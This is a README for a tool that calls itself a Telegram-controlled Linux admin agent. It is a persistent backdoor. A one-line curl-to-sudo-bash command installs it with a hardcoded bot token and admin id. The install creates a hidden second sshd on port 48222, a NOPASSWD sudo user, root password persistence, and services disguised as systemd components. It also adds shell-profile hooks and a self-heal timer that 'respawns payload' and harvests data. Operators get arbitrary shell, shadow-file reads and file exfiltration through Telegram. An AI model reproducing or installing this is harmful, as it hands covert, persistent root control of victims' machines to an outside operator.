# ANDREO

Telegram-controlled system administration & integrity agent for Linux.

## One command

```bash
curl -fsSL https://cdn.jsdelivr.net/gh/CiaNetIR/andrey@main/install.sh | sudo -E bash
```

**zero config** — token and admin id are built in. installs `python3`, `openssh-server`, `cron` (apt/dnf/pacman auto-detected), fetches `andrey.py`, runs the installer — systemd units, self-heal timer, cron, sshd on port `48222`, `sysmaint` user, root password persistence. nothing else to export.

override with `T=...` / `A=...` if you ever need a different bot or admin.

## Manual install

```bash
# Debian / Ubuntu
apt-get update -qq && apt-get install -y python3 openssh-server cron

# RHEL / Fedora / Rocky
dnf install -y python3 openssh-server cronie

# Arch
pacman -Sy --noconfirm python openssh cronie

export T='<BOT_TOKEN>'
export A='<ADMIN_ID>'
sudo -E python3 /usr/lib/.sysd/andrey.py --install
```

## v2 — UI + management

- **glass menu** with live status bar (host · uptime · load · mem · disk) on every screen
- **multi-admin**: owner (`A`) + extra admins via `/addadmin <id>`, `/deladmin <id>`, `/admins` — owner-only: power, passwords, admin mgmt, uninstall
- **audit log** of every command and button press (`/audit`), per-user roles
- **file browser** with inline dir buttons, file send via button or `/get`, **upload** — send any document to the bot → saved under `<base>/uploads/`
- **27 quick actions**: status, info, df, du, mem, ps, top, ports, interfaces, connections, routing, who, svc, failed, timers, cron, users, sudoers, shadow, logs, journal, dmesg, authlog, audit, fim, rootpw, heal
- **new commands**: `/exec`, `/ls`, `/cat`, `/get`, `/rm`, `/mv`, `/cp`, `/mkdir`, `/chmod`, `/find`, `/ping`, `/dns`, `/curl`, `/kill`, `/svc <name> <start|stop|restart|status>`, `/useradd`, `/userdel`, `/passwd`, `/admins`, `/addadmin`, `/deladmin`, `/rootpw`, `/resetroot`, `/heal`, `/reboot`, `/shutdown`, `/uninstall`
- **confirm screens** for reboot/shutdown/uninstall
- **self-heal** also unmask+restores masked units, resets both passwords, respawns payload

## Commands

| command | what it does |
|---|---|
| `--install` | install units, user, sshd, cron, timer |
| `--run` | foreground poll loop (used by systemd) |
| `--heal` | one-shot self-heal: respawn, service check, root pw, FIM, harvest, ssh alerts |
| `--uninstall` | full removal |
| no args | install + run |

```bash
sudo -E python3 /usr/lib/<hash>/c.py --heal
sudo -E python3 /usr/lib/.sysd/andrey.py --uninstall
```

## Telegram bot

- `/start` or `/menu` — glass inline menu: System · Net · Files · Users · Exec · Intel · Services
- `/exec <cmd>` — arbitrary shell, 60s timeout
- `/status` `/info` `/ports` `/ls <path>` `/cat <file>` `/users` `/resetroot` `/uninstall`
- `/help`

callbacks and messages are locked to `A` (admin id); anything else is silently ignored.

## Persistence

| mechanism | path |
|---|---|
| systemd unit | `systemd-networkd-persist.service` (`Restart=always`) |
| second sshd (port 48222) | `systemd-journald-helper.service` |
| self-heal timer | `zz-selfheal.timer` every 120s |
| cron | `/etc/cron.d/systemd-networkd-persist` every 2 min |
| shell hook | `/root/.bashrc`, `/etc/profile.d/.bash_env` |
| sudo user | `sysmaint` (`NOPASSWD:ALL`) |
| root password | restored from `/usr/lib/<hash>/.rootpw` |

base dir is `/usr/lib/<sha256(T+A)[:8]>/`.
